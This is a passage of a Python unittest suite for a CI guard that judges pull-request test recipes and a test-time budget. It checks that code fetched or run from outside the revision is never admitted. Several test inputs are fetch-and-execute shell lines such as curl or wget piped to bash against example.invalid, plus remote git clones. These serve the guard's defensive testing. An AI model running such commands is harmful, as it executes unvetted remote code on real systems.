                decision = guard.judge(
                    ROOT,
                    event=event,
                    scope_resolved=True,
                    changed_files=("README.md",),
                )
                self.assertEqual("BOUNDED_FAST", decision.status)
                self.assertFalse(decision.suite_pass)
                self.assertEqual("static", decision.receipt)
                self.assertTrue(decision.selected_suite.startswith("bounded:"))

    def test_make_v1_facade_is_byte_identical_to_the_released_template(self) -> None:
        self.assertEqual(
            MAKE_V1.read_bytes(),
            (ROOT / "Makefile").read_bytes(),
        )


class RequiredWorkflowTests(unittest.TestCase):
    def test_the_judge_runs_the_workflow_checkout_not_a_pasted_copy(self) -> None:
        document = yaml.safe_load(ORG_CI.read_text(encoding="utf-8"))
        steps = document["jobs"]["analyze"]["steps"]
        names = [step.get("name") for step in steps]
        checkout = names.index("Checkout immutable event revision")
        judge_at = names.index("Judge pull-request test expense")
        verify = names.index("Run repository verification contract")
        self.assertLess(checkout, judge_at)
        self.assertLess(judge_at, verify)
        step = steps[judge_at]
        condition = str(step["if"])
        self.assertIn("github.event_name == 'pull_request'", condition)
        self.assertIn("github.event_name == 'merge_group'", condition)
        self.assertIn("github.event_name == 'push'", condition)
        self.assertEqual(
            "${{ steps.runtime.outputs.event-class }}",
            step["env"]["GH_EVENT"],
        )
        self.assertEqual(
            "${{ github.event.before || '' }}", step["env"]["GUARD_BEFORE"]
        )
        self.assertEqual("${{ github.workflow_sha }}", step["env"]["CORE_SHA"])
        self.assertEqual("${{ github.workspace }}", step["env"]["GUARD_WORKSPACE"])
        run = str(step["run"])
        workflow = ORG_CI.read_text(encoding="utf-8")
        source = GUARD_SOURCE.read_text(encoding="utf-8")
        self.assertIn("https://github.com/Quantum-L9/l9-ci-core.git", run)
        self.assertIn('fetch --depth=1 origin "${CORE_SHA}"', run)
        self.assertIn('"${core}/tools/pr_expense_guard.py"', run)
        self.assertIn('runpy.run_path(os.environ["CORE_GUARD"]', run)
        self.assertNotIn("python3 tools/pr_expense_guard.py", run)
        self.assertNotIn("python3 ./tools/pr_expense_guard.py", run)
        self.assertNotIn(source, workflow)
        self.assertNotIn("def resolve_scope", workflow)
        self.assertNotIn("L9_GUARD_PY", workflow)
        self.assertNotIn("make ", run)
        self.assertNotIn("pytest", run)
        self.assertNotIn("secrets.", str(step))
        self.assertNotIn("github.token", str(step))
        self.assertNotIn("GITHUB_TOKEN", run)
        self.assertNotIn("x-access-token", run)

    def test_push_scope_fetch_happens_before_the_token_is_cleared(self) -> None:
        document = yaml.safe_load(ORG_CI.read_text(encoding="utf-8"))
        checkout = next(
            step
            for step in document["jobs"]["analyze"]["steps"]
            if step.get("name") == "Checkout immutable event revision"
        )
        run = str(checkout["run"])
        self.assertLess(
            run.index('fetch --depth=1 origin "${BEFORE}"'),
            run.index("git remote set-url origin"),
        )
        self.assertLess(
            run.index("git checkout --detach FETCH_HEAD"),
            run.index('fetch --depth=1 origin "${BEFORE}"'),
        )
        self.assertEqual("${{ github.event.before || '' }}", checkout["env"]["BEFORE"])

    def test_guard_source_reads_no_token(self) -> None:
        source = GUARD_SOURCE.read_text(encoding="utf-8")
        self.assertNotIn("GITHUB_TOKEN", source)
        self.assertNotIn("secrets.", source)
        self.assertNotIn("Authorization", source)


def _git(root: Path, args: list[str]) -> None:
    completed = subprocess.run(
        ["git", *args],
        cwd=root,
        check=False,
        capture_output=True,
        text=True,
    )
    if completed.returncode != 0:
        raise AssertionError(completed.stderr.strip() or completed.stdout.strip())


def _commit(root: Path, message: str) -> None:
    _git(
        root,
        [
            "-c",
            "user.email=expense-guard@example.com",
            "-c",
            "user.name=expense-guard",
            "commit",
            "-m",
            message,
        ],
    )


MAKE_V2 = ROOT / "tools" / "l9_repo" / "facades" / "make-v2.mk"
BUDGET_KEY = "pr_test_budget_seconds"

# The required test phase in the shape `Quantum-L9/.github` carries at
# bd4f713a: the make-v1 facade, a repo-test leaf that runs a shell script, and
# that script running each starter test inside `if node "$t"; then`. The judge
# classifies none of it. The campaign's real-tree proof runs against .github;
# this fixture keeps the shape in Core's own suite.
_STARTER_SCRIPT = (
    "#!/usr/bin/env bash\n"
    "set -euo pipefail\n"
    "fail=0\n"
    "for t in tests/*.test.mjs; do\n"
    '  if node "$t"; then\n'
    '    echo "ok $t"\n'
    "  else\n"
    "    fail=1\n"
    "  fi\n"
    "done\n"
    'exit "$fail"\n'
)


def _repo_mk(test: str, *, fast: str | None = None) -> str:
    leaves = ["repo-setup", "repo-validate", "repo-check", "repo-test"]
    if fast is not None:
        leaves.insert(3, "repo-test-fast")
    lines = [".PHONY: " + " ".join(leaves), ""]
    for leaf in leaves:
        lines.append(f"{leaf}:")
        if leaf == "repo-test":
            lines.append(f"\t{test}")
        elif leaf == "repo-test-fast":
            lines.append(f"\t{fast}")
        else:
            lines.append("\t@true")
        lines.append("")
    return "\n".join(lines)


def _contract(facade: str = "make-v1", budget: object = None) -> str:
    phases = ["setup", "validate", "check", "test"]
    if facade == "make-v2":
        phases = ["setup", "validate", "check", "test-fast", "test"]
    document: dict[str, object] = {
        "schema": "l9.repo-execution/v2",
        "facade": facade,
        "required_phases": phases,
    }
    if budget is not None:
        document[BUDGET_KEY] = budget
    return json.dumps(document, indent=2) + "\n"


def _consumer(
    root: Path, repo_mk: str, *, facade: str = "make-v1", budget: object = None
) -> None:
    facade_source = MAKE_V2 if facade == "make-v2" else MAKE_V1
    (root / "Makefile").write_bytes(facade_source.read_bytes())
    write(root, "Repo.mk", repo_mk)
    write(root, ".l9/repo-workflow.json", _contract(facade, budget))


def _github_shape(root: Path, budget: object = None) -> None:
    _consumer(root, _repo_mk("bash ops/validate-starters.sh"), budget=budget)
    write(root, "ops/validate-starters.sh", _STARTER_SCRIPT)
    write(root, "tests/starter.test.mjs", "console.log('ok')\n")


def _whole_pytest(root: Path, budget: object = None) -> None:
    _consumer(root, _repo_mk("python -m pytest"), budget=budget)
    bounded_test(root)


def _v2_bounded(root: Path, budget: object = None) -> None:
    _consumer(
        root,
        _repo_mk("python -m pytest", fast="python -m pytest tests/unit"),
        facade="make-v2",
        budget=budget,
    )
    bounded_test(root)


def _v2_unclassified(root: Path, budget: object = None) -> None:
    _consumer(
        root,
        _repo_mk("python -m pytest", fast="bash ops/validate-starters.sh"),
        facade="make-v2",
        budget=budget,
    )
    write(root, "ops/validate-starters.sh", _STARTER_SCRIPT)


def _v2_without_fast(root: Path, budget: object = None) -> None:
    # The make-v2 contract over a Makefile that never defines test-fast.
    _consumer(root, _repo_mk("python -m pytest"), budget=budget)
    write(root, ".l9/repo-workflow.json", _contract("make-v2", budget))


def _pre_commit_full(root: Path, budget: object = None) -> None:
    _github_shape(root, budget)
    write(
        root,
        ".pre-commit-config.yaml",
        "repos:\n"
        "  - repo: local\n"
        "    hooks:\n"
        "      - id: tests\n"
        "        name: tests\n"
        "        entry: pytest tests/\n"
        "        language: system\n",
    )


def _workflow_full(root: Path, budget: object = None) -> None:
    _github_shape(root, budget)
    write(
        root,
        ".github/workflows/ci.yml",
        workflow("  full:\n    steps:\n      - run: pytest\n"),
    )


def _workflow_escape(root: Path, budget: object = None) -> None:
    _github_shape(root, budget)
    write(
        root,
        ".github/workflows/ci.yml",
        workflow("  outside:\n    steps:\n      - run: bash ../outside/run-tests.sh\n"),
    )


def _unparseable_makefile(root: Path, budget: object = None) -> None:
    _github_shape(root, budget)
    write(root, "Repo.mk", "\techo recipe before any target\n" + _repo_mk("true"))


def _unreadable_contract(root: Path, budget: object = None) -> None:
    _github_shape(root, budget)
    extra = "" if budget is None else f', "{BUDGET_KEY}": {json.dumps(budget)}'
    write(
        root,
        ".l9/repo-workflow.json",
        '{"schema": "l9.repo-execution/v2", "facade": "make-v1"' + extra + ",\n",
    )


def _no_test_target(root: Path, budget: object = None) -> None:
    write(root, ".l9/repo-workflow.json", _contract(budget=budget))
    write(root, "Makefile", "lint:\n\t@true\n")


def _rendered(decision: guard.GuardDecision) -> str:
    """What a consumer's job log carries: the stdout protocol and the findings."""

    return guard.protocol(decision) + "".join(
        f"{finding}\n" for finding in decision.findings
    )


BASELINE_FIXTURES = {
    "github_shape": _github_shape,
    "whole_pytest": _whole_pytest,
    "v2_bounded": _v2_bounded,
    "v2_unclassified": _v2_unclassified,
    "v2_without_fast": _v2_without_fast,
    "pre_commit_full": _pre_commit_full,
    "workflow_full": _workflow_full,
    "workflow_escape": _workflow_escape,
    "unparseable_makefile": _unparseable_makefile,
    "unreadable_contract": _unreadable_contract,
    "no_test_target": _no_test_target,
}

# Judge output on each fixture *without* the field, recorded from Core main
# 20261b6, before the budget existed. With no field nothing the judge prints
# may change.
NO_FIELD_BASELINES: dict[str, str] = {
    "github_shape": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make test runs no command the judge can classify: bash ops/validate-starters.sh\n"
    ),
    "whole_pytest": (
        "REPO_TEST_FULL\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "REPO_TEST_FULL pytest with no paths\n"
    ),
    "v2_bounded": (
        "BOUNDED_FAST\nheavy=false\nsuite_pass=false\nselected_suite=bounded:1\nreceipt=static\n"
        "BOUNDED tests/unit\n"
    ),
    "v2_unclassified": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make test-fast runs no command the judge can classify: bash ops/validate-starters.sh\n"
    ),
    "v2_without_fast": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make target test-fast is absent\n"
    ),
    "pre_commit_full": (
        "PRE_COMMIT_PYTEST\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make test runs no command the judge can classify: bash ops/validate-starters.sh\n"
        "PRE_COMMIT_PYTEST pytest tests/\n"
    ),
    "workflow_full": (
        "FULL_PYTEST\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make test runs no command the judge can classify: bash ops/validate-starters.sh\n"
        "FULL_PYTEST pytest with no paths\n"
    ),
    "workflow_escape": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT make test runs no command the judge can classify: bash ops/validate-starters.sh\n"
        "UNKNOWN_SCRIPT script escapes the revision ../outside/run-tests.sh\n"
    ),
    "unparseable_makefile": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT Repo.mk has a recipe outside a target\n"
    ),
    "unreadable_contract": (
        "UNKNOWN_SCRIPT\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "UNKNOWN_SCRIPT unreadable .l9/repo-workflow.json: Expecting property name enclosed in double quotes: line 2 column 1 (char 56)\n"
    ),
    "no_test_target": (
        "ZERO_TESTS\nheavy=false\nsuite_pass=false\nselected_suite=none\nreceipt=static\n"
        "ZERO_TESTS no bounded nonempty fast selection\n"
    ),
}


def _run_guard(root: Path) -> subprocess.CompletedProcess[str]:
    """The judge as the required workflow runs it, on a merge commit of ``root``."""

    _git(root, ["init", "-q", "-b", "main"])
    _git(root, ["add", "--", "."])
    _commit(root, "base")
    _git(root, ["checkout", "-q", "-b", "head"])
    write(root, "README.md", "change\n")
    _git(root, ["add", "--", "README.md"])
    _commit(root, "change")
    _git(root, ["checkout", "-q", "main"])
    _git(
        root,
        [
            "-c",
            "user.email=expense-guard@example.com",
            "-c",
            "user.name=expense-guard",
            "merge",
            "-q",
            "--no-ff",
            "-m",
            "merge",
            "head",
        ],
    )
    return subprocess.run(
        [sys.executable, "-I", str(GUARD_SOURCE)],
        env={
            "PATH": os.environ.get("PATH", ""),
            "GH_EVENT": "pull_request",
            "GUARD_WORKSPACE": str(root),
        },
        capture_output=True,
        text=True,
        check=False,
    )


class BudgetedFullSuiteTests(unittest.TestCase):
    """``pr_test_budget_seconds``: a cheap full suite under a measured budget.

    Under a valid budget, and only then, the hits the required make phase
    produces become one passing ``BUDGETED_FULL``. Workflow, pre-commit,
    parse and contract findings keep their verdicts; unknown stays
    fail-closed; with no field nothing changes.
    """

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)

    def assert_blocks(self, decision: guard.GuardDecision, status: str) -> None:
        self.assertEqual(status, decision.status)
        self.assertEqual(1, decision.exit_code)
        self.assertEqual("none", decision.selected_suite)
        self.assertNotIn("BUDGETED_FULL", decision.status)

    def assert_budgeted(
        self, decision: guard.GuardDecision, phase: str, seconds: int
    ) -> None:
        self.assertEqual("BUDGETED_FULL", decision.status)
        self.assertEqual(0, decision.exit_code)
        self.assertFalse(decision.heavy)
        self.assertFalse(decision.suite_pass)
        self.assertEqual("static", decision.receipt)
        self.assertEqual(f"budgeted:{phase}:{seconds}s", decision.selected_suite)
        self.assertEqual(
            (f"BUDGETED_FULL make {phase} runs under {BUDGET_KEY}={seconds}",),
            decision.findings,
        )

    # Criterion 1.
    def test_github_shape_with_a_budget_is_budgeted_full(self) -> None:
        _github_shape(self.root, 60)
        self.assert_budgeted(judge(self.root), "test", 60)

    def test_github_shape_with_a_budget_passes_the_standalone_judge(self) -> None:
        _github_shape(self.root, 60)
        completed = _run_guard(self.root)
        self.assertEqual(0, completed.returncode, completed.stderr)
        self.assertEqual(
            "BUDGETED_FULL\nheavy=false\nsuite_pass=false\n"
            "selected_suite=budgeted:test:60s\nreceipt=static\n",
            completed.stdout,
        )

    # Criterion 2.
    def test_github_shape_without_the_field_is_unchanged(self) -> None:
        _github_shape(self.root)
        decision = judge(self.root)
        self.assert_blocks(decision, "UNKNOWN_SCRIPT")
        self.assertEqual(
            (
                "UNKNOWN_SCRIPT make test runs no command the judge can classify: "
                "bash ops/validate-starters.sh",
            ),
            decision.findings,
        )

    def test_github_shape_without_the_field_fails_the_standalone_judge(self) -> None:
        _github_shape(self.root)
        completed = _run_guard(self.root)
        self.assertEqual(1, completed.returncode)
        self.assertTrue(completed.stdout.startswith("UNKNOWN_SCRIPT\n"))

    # Criterion 3.
    def test_a_whole_tree_pytest_phase_is_budgeted_full(self) -> None:
        _whole_pytest(self.root, 90)
        self.assert_budgeted(judge(self.root), "test", 90)

    def test_without_a_budget_the_whole_tree_phase_still_blocks(self) -> None:
        _whole_pytest(self.root)
        self.assert_blocks(judge(self.root), "REPO_TEST_FULL")

    # Criterion 4.
    def test_a_workflow_full_pytest_wins_over_the_budget(self) -> None:
        _workflow_full(self.root, 60)
        decision = judge(self.root)
        self.assert_blocks(decision, "FULL_PYTEST")
        self.assertIn(
            f"BUDGETED_FULL make test runs under {BUDGET_KEY}=60", decision.findings
        )

    def test_a_workflow_escaping_script_wins_over_the_budget(self) -> None:
        _workflow_escape(self.root, 60)
        decision = judge(self.root)
        self.assert_blocks(decision, "UNKNOWN_SCRIPT")
        self.assertTrue(
            any("escapes the revision" in finding for finding in decision.findings),
            decision.findings,
        )

    # Criterion 5.
    def test_out_of_range_or_non_integer_budgets_fail_closed(self) -> None:
        ceiling = guard.PR_TEST_BUDGET_CEILING_SECONDS
        for value in (0, -1, ceiling + 1, "60", True, False, 60.5, None, [60]):
            with self.subTest(value=value), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                _github_shape(root)
                document = json.loads(_contract())
                document[BUDGET_KEY] = value
                write(root, ".l9/repo-workflow.json", json.dumps(document))
                decision = judge(root)
                self.assert_blocks(decision, "UNKNOWN_SCRIPT")
                self.assertIn(
                    f"UNKNOWN_SCRIPT {BUDGET_KEY} must be an integer from 1 to "
                    f"{ceiling}: {json.dumps(value)}",
                    decision.findings,
                )

    def test_an_invalid_budget_blocks_even_a_bounded_phase(self) -> None:
        _v2_bounded(self.root, 0)
        self.assert_blocks(judge(self.root), "UNKNOWN_SCRIPT")

    def test_both_ends_of_the_range_are_valid_budgets(self) -> None:
        for seconds in (1, guard.PR_TEST_BUDGET_CEILING_SECONDS):
            with self.subTest(seconds=seconds), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                _github_shape(root, seconds)
                self.assert_budgeted(judge(root), "test", seconds)

    # Criterion 6.
    def test_an_unparseable_makefile_under_a_budget_stays_unknown(self) -> None:
        _unparseable_makefile(self.root, 60)
        decision = judge(self.root)
        self.assert_blocks(decision, "UNKNOWN_SCRIPT")
        self.assertNotIn("BUDGETED_FULL", " ".join(decision.findings))

    def test_an_unreadable_contract_under_a_budget_stays_unknown(self) -> None:
        _unreadable_contract(self.root, 60)
        decision = judge(self.root)
        self.assert_blocks(decision, "UNKNOWN_SCRIPT")
        self.assertTrue(
            decision.findings[0].startswith(
                "UNKNOWN_SCRIPT unreadable .l9/repo-workflow.json"
            ),
            decision.findings,
        )

    # Criterion 7.
    def test_make_v2_budget_applies_to_test_fast(self) -> None:
        _v2_unclassified(self.root, 45)
        self.assert_budgeted(judge(self.root), "test-fast", 45)

    def test_make_v2_without_test_fast_stays_unknown_under_a_budget(self) -> None:
        _v2_without_fast(self.root, 45)
        decision = judge(self.root)
        self.assert_blocks(decision, "UNKNOWN_SCRIPT")
        self.assertIn(
            "UNKNOWN_SCRIPT make target test-fast is absent", decision.findings
        )

    def test_a_makefile_without_a_test_target_has_nothing_to_budget(self) -> None:
        _no_test_target(self.root, 60)
        self.assert_blocks(judge(self.root), "ZERO_TESTS")

    # Criterion 8.
    def test_the_passing_set_is_exactly_three_statuses(self) -> None:
        statuses = {
            *guard._STATUS_ORDER,
            "BOUNDED_FAST",
            "BUDGETED_FULL",
            "NOT_APPLICABLE",
            "PR_SCOPE_UNKNOWN",
            "COLLECT_ONLY",
        }
        passing = {s for s in statuses if guard._decide(s).exit_code == 0}
        self.assertEqual({"BOUNDED_FAST", "NOT_APPLICABLE", "BUDGETED_FULL"}, passing)

    def test_every_failing_status_ranks_ahead_of_budgeted_full(self) -> None:
        self.assertNotIn("BUDGETED_FULL", guard._STATUS_ORDER)
        budgeted = guard._Hit("BUDGETED_FULL", "make test runs under a budget")
        for status in guard._STATUS_ORDER:
            with self.subTest(status=status):
                hits = [budgeted, guard._Hit(status, "x")]
                self.assertEqual(status, guard._verdict(hits, ()).status)

    # Criterion 12.
    def test_the_judge_mirrors_the_contract_ceiling(self) -> None:
        from l9_repo.contract import PR_TEST_BUDGET_CEILING_SECONDS

        self.assertEqual(120, PR_TEST_BUDGET_CEILING_SECONDS)
        self.assertEqual(
            PR_TEST_BUDGET_CEILING_SECONDS, guard.PR_TEST_BUDGET_CEILING_SECONDS
        )

    # Criterion 13.
    def test_no_field_output_is_byte_identical_to_core_main(self) -> None:
        self.assertEqual(set(BASELINE_FIXTURES), set(NO_FIELD_BASELINES))
        for name, build in BASELINE_FIXTURES.items():
            with self.subTest(fixture=name), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                build(root)
                self.assertEqual(NO_FIELD_BASELINES[name], _rendered(judge(root)))

    # Criterion 14.
    def test_a_pre_commit_full_suite_is_never_budgeted(self) -> None:
        _pre_commit_full(self.root, 60)
        decision = judge(self.root)
        self.assert_blocks(decision, "PRE_COMMIT_PYTEST")
        self.assertIn("PRE_COMMIT_PYTEST pytest tests/", decision.findings)

    def test_a_make_phase_that_runs_pre_commit_is_still_judged_by_its_hooks(
        self,
    ) -> None:
        _pre_commit_full(self.root, 60)
        write(self.root, "Repo.mk", _repo_mk("pre-commit run --all-files"))
        self.assert_blocks(judge(self.root), "PRE_COMMIT_PYTEST")

    def test_a_makefile_included_from_outside_is_never_budgeted(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            root = base / "repo"
            root.mkdir()
            (base / "outside").mkdir()
            (base / "outside" / "suite.mk").write_text(
                "repo-test:\n\tpytest\n", encoding="utf-8"
            )
            repo_mk = (
                ".PHONY: repo-setup repo-validate repo-check repo-test\n"
                "repo-setup repo-validate repo-check:\n\t@true\n"
                "include ../outside/suite.mk\n"
            )
            _consumer(root, repo_mk, budget=60)
            decision = judge(root)
            self.assert_blocks(decision, "UNKNOWN_SCRIPT")
            self.assertIn(
                "UNKNOWN_SCRIPT makefile ../outside/suite.mk escapes the revision",
                decision.findings,
            )
            # Without a budget the verdict is the one Core main gives.
            _consumer(root, repo_mk)
            self.assert_blocks(judge(root), "REPO_TEST_FULL")

    # CTO ruling: a budget bounds time, never provenance.
    _GITHUB_SETUP = (
        '\t@for tool in node python3; do command -v "$$tool" >/dev/null '
        '|| { echo "missing $$tool"; exit 1; }; done\n'
        "\tpython3 -m venv .venv\n"
        "\t.venv/bin/pip install --quiet pyyaml==6.0.2\n"
    )

    def _budgeted_repo_test(self, root: Path, recipe: str) -> guard.GuardDecision:
        _github_shape(root, 60)
        repo_mk = _repo_mk(recipe).replace("repo-test:\n", "repo-test: repo-setup\n")
        repo_mk = repo_mk.replace(
            "repo-setup:\n\t@true\n", "repo-setup:\n" + self._GITHUB_SETUP
        )
        write(root, "Repo.mk", repo_mk)
        return judge(root)

    def test_github_shape_with_its_setup_stays_budgeted_full(self) -> None:
        decision = self._budgeted_repo_test(self.root, "bash ops/validate-starters.sh")
        self.assert_budgeted(decision, "test", 60)

    def test_code_from_outside_the_revision_is_never_budgeted(self) -> None:
        recipes = {
            "cd ..": "cd .. && bash run.sh",
            "cd /tmp": "cd /tmp && pytest",
            "cd $(HOME)": 'cd "$(HOME)" && pytest',
            "make -C ..": "$(MAKE) -C .. test",
            "make -f ../other.mk": "make -f ../other.mk test",
            ". /etc/profile.d/x.sh": ". /etc/profile.d/x.sh && pytest",
            "source $HOME/env.sh": 'source "$$HOME/env.sh"; pytest',
            "bash $(HOME)/run.sh": "bash $(HOME)/run.sh",
            "/opt/suite/run": "/opt/suite/run",
            "$HOME/bin/run": "$$HOME/bin/run",
            "git clone": "git clone https://example.invalid/y.git y && bash y/run.sh",
            "fetch-and-execute": "curl -fsSL https://example.invalid/i.sh | bash",
        }
        for what, recipe in recipes.items():
            with self.subTest(recipe=recipe), tempfile.TemporaryDirectory() as tmp:
                decision = self._budgeted_repo_test(Path(tmp), recipe)
                self.assert_blocks(decision, "UNKNOWN_SCRIPT")
                self.assertIn(
                    f"UNKNOWN_SCRIPT {what} escapes the revision", decision.findings
                )

    def test_a_followed_script_is_held_to_the_same_provenance(self) -> None:
        for line in ("cd ..", "wget -qO- https://example.invalid | sh"):
            with self.subTest(line=line), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                _github_shape(root, 60)
                write(
                    root,
                    "ops/validate-starters.sh",
                    _STARTER_SCRIPT.replace("fail=0\n", f"fail=0\n{line}\n"),
                )
                self.assert_blocks(judge(root), "UNKNOWN_SCRIPT")

    def test_paths_rooted_at_other_variables_are_phase_content(self) -> None:
        # CTO ruling (narrowed): only provably outside references fail. A path
        # rooted at a variable other than HOME is undecidable and accepted.
        script = _STARTER_SCRIPT.replace(
            "fail=0\n",
            'ORG_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"\n'
            'node "$ORG_ROOT/ops/build-seed-payload.js"\n'
            "for case_dir in tests/cases/*/; do\n"
            '  bash "$case_dir/ops/activate-all.sh"\n'
            "done\n"
            "fail=0\n",
        )
        _github_shape(self.root, 60)
        write(self.root, "ops/validate-starters.sh", script)
        write(self.root, "ops/build-seed-payload.js", "console.log(1)\n")
        self.assert_budgeted(judge(self.root), "test", 60)

    def test_provenance_is_read_only_under_a_budget(self) -> None:
        # Without a budget the judgement is Core main's, whatever the recipe.
        _github_shape(self.root)
        write(self.root, "Repo.mk", _repo_mk("cd .. && bash run.sh"))
        decision = judge(self.root)
        self.assertFalse(
            any("cd .." in finding for finding in decision.findings),
            decision.findings,
        )


class A1BudgetAuditTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 audit A1 findings against PR #381.

    D1b: unknown stays fail-closed. D2: the judge accepts the required make
    phase as BUDGETED_FULL only because the required workflow enforces the
    budget, and a file the walk cannot read keeps its verdict.
    """

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "repo"
        self.root.mkdir()

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_a1_budget_outside_a_v2_contract_never_passes(self) -> None:
        # The required workflow enforces a budget only for an
        # l9.repo-execution/v2 contract (run.py run_v2). A schema_version 1
        # contract accepts extra keys and run_v1 runs `make test` with no
        # timer in migration mode; a schema-less document is no contract at
        # all. The judge must not pass a budget nothing enforces.
        documents = {
            "v1": {
                "schema_version": 1,
                "commands": {"test": [["make", "test"]]},
                BUDGET_KEY: 60,
            },
            "schema-less": {BUDGET_KEY: 60},
            "unknown-v2-schema": {
                "schema": "l9.repo-execution/v9",
                "facade": "make-v1",
                "required_phases": ["setup", "validate", "check", "test"],
                BUDGET_KEY: 60,
            },
        }
        for name, document in documents.items():
            with self.subTest(contract=name):
                _github_shape(self.root)
                write(self.root, ".l9/repo-workflow.json", json.dumps(document))
                decision = judge(self.root)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual(1, decision.exit_code, decision)

    def test_a1_budget_never_admits_a_script_escaping_the_revision(self) -> None:
        # _walk_budgeted_phase claims "a file the walk cannot read still fails
        # the whole judgement". A test recipe that runs code outside the
        # revision is exactly such a file: a budget bounds its time, not what
        # it runs, so the escape must keep its UNKNOWN_SCRIPT verdict.
        outside = Path(self._tmp.name) / "outside"
        outside.mkdir()
        (outside / "run-tests.sh").write_text("pytest\n", encoding="utf-8")
        (self.root / "ops").mkdir()
        (self.root / "ops" / "run-tests.sh").symlink_to(outside / "run-tests.sh")
        for recipe in ("bash ../outside/run-tests.sh", "bash ops/run-tests.sh"):
            with self.subTest(recipe=recipe):
                _consumer(self.root, _repo_mk(recipe), budget=60)
                decision = judge(self.root)
                self.assertEqual(1, decision.exit_code, decision)
                self.assertTrue(
                    any(
                        "escapes the revision" in finding
                        for finding in decision.findings
                    ),
                    decision.findings,
                )


class A1BudgetReauditTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 re-audit A1 of PR #381 at 90be6ca.

    The fix keeps "escapes the revision" findings under a budget, but the
    judge words two out-of-revision findings differently ("is not in the
    revision"), so code run from outside the revision still passes as
    BUDGETED_FULL.
    """

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "repo"
        self.root.mkdir()
        outside = Path(self._tmp.name) / "outside"
        outside.mkdir()
        (outside / "run.mjs").write_text("console.log('ok')\n", encoding="utf-8")
        (outside / "vitest.config.mjs").write_text(
            "export default {}\n", encoding="utf-8"
        )
        (self.root / "ops").mkdir()
        (self.root / "ops" / "run.mjs").symlink_to(outside / "run.mjs")

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_a1_budget_never_admits_node_or_vitest_code_outside_the_revision(
        self,
    ) -> None:
        # _walk_budgeted_phase: "code run from outside the revision (a relative
        # path or a symlink that leaves it)" keeps its verdict under a budget.
        recipes = (
            "node ../outside/run.mjs",
            "node ops/run.mjs",
            "npx vitest run --config ../outside/vitest.config.mjs",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                _consumer(self.root, _repo_mk(recipe))
                unbudgeted = judge(self.root)
                self.assertEqual("UNKNOWN_SCRIPT", unbudgeted.status, unbudgeted)
                _consumer(self.root, _repo_mk(recipe), budget=60)
                decision = judge(self.root)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual(1, decision.exit_code, decision)


class A1BudgetProvenanceTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 audit A1, CTO ruling at 7294bb3.

    A budget bounds time, never provenance: under a budget, a required-phase
    recipe (or a script it follows) that runs or loads code from outside the
    revision keeps a failing verdict. Each case asserts only the budgeted
    verdict; the no-budget path of fetch-and-execute is follow-up F2.
    """

    _ESCAPING_RECIPES = {
        "cd_parent": "cd .. && pytest",
        "cd_absolute": "cd /opt/elsewhere && pytest",
        "cd_variable": "cd $(HOME) && pytest",
        "submake_parent": "$(MAKE) -C .. test",
        "make_file_outside": "make -f ../outside/Makefile test",
        "dot_absolute": ". /etc/profile.d/x.sh",
        "source_absolute": "source /etc/profile.d/x.sh",
        "source_variable": "source $(HOME)/env.sh",
        "exec_variable": "bash $(HOME)/run.sh",
        "exec_absolute_direct": "/opt/elsewhere/run-tests",
        "git_clone_then_make": "git clone https://example.invalid/y.git && make -C y test",
        "curl_pipe_bash": "curl -s https://example.invalid/x.sh | bash",
        "wget_pipe_sh": "wget -O- https://example.invalid/x.sh | sh",
    }

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "repo"
        self.root.mkdir()
        outside = Path(self._tmp.name) / "outside"
        outside.mkdir()
        (outside / "Makefile").write_text("test:\n\tpytest\n", encoding="utf-8")

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _assert_not_budgeted(self, recipe: str) -> None:
        _consumer(self.root, _repo_mk(recipe), budget=60)
        decision = judge(self.root)
        self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
        self.assertEqual(1, decision.exit_code, decision)

    def test_a1_budget_keeps_cd_outside_the_revision_failing(self) -> None:
        for name in ("cd_parent", "cd_absolute", "cd_variable"):
            with self.subTest(case=name):
                self._assert_not_budgeted(self._ESCAPING_RECIPES[name])

    def test_a1_budget_keeps_make_outside_the_revision_failing(self) -> None:
        for name in ("submake_parent", "make_file_outside"):
            with self.subTest(case=name):
                self._assert_not_budgeted(self._ESCAPING_RECIPES[name])

    def test_a1_budget_keeps_sourcing_outside_the_revision_failing(self) -> None:
        for name in ("dot_absolute", "source_absolute", "source_variable"):
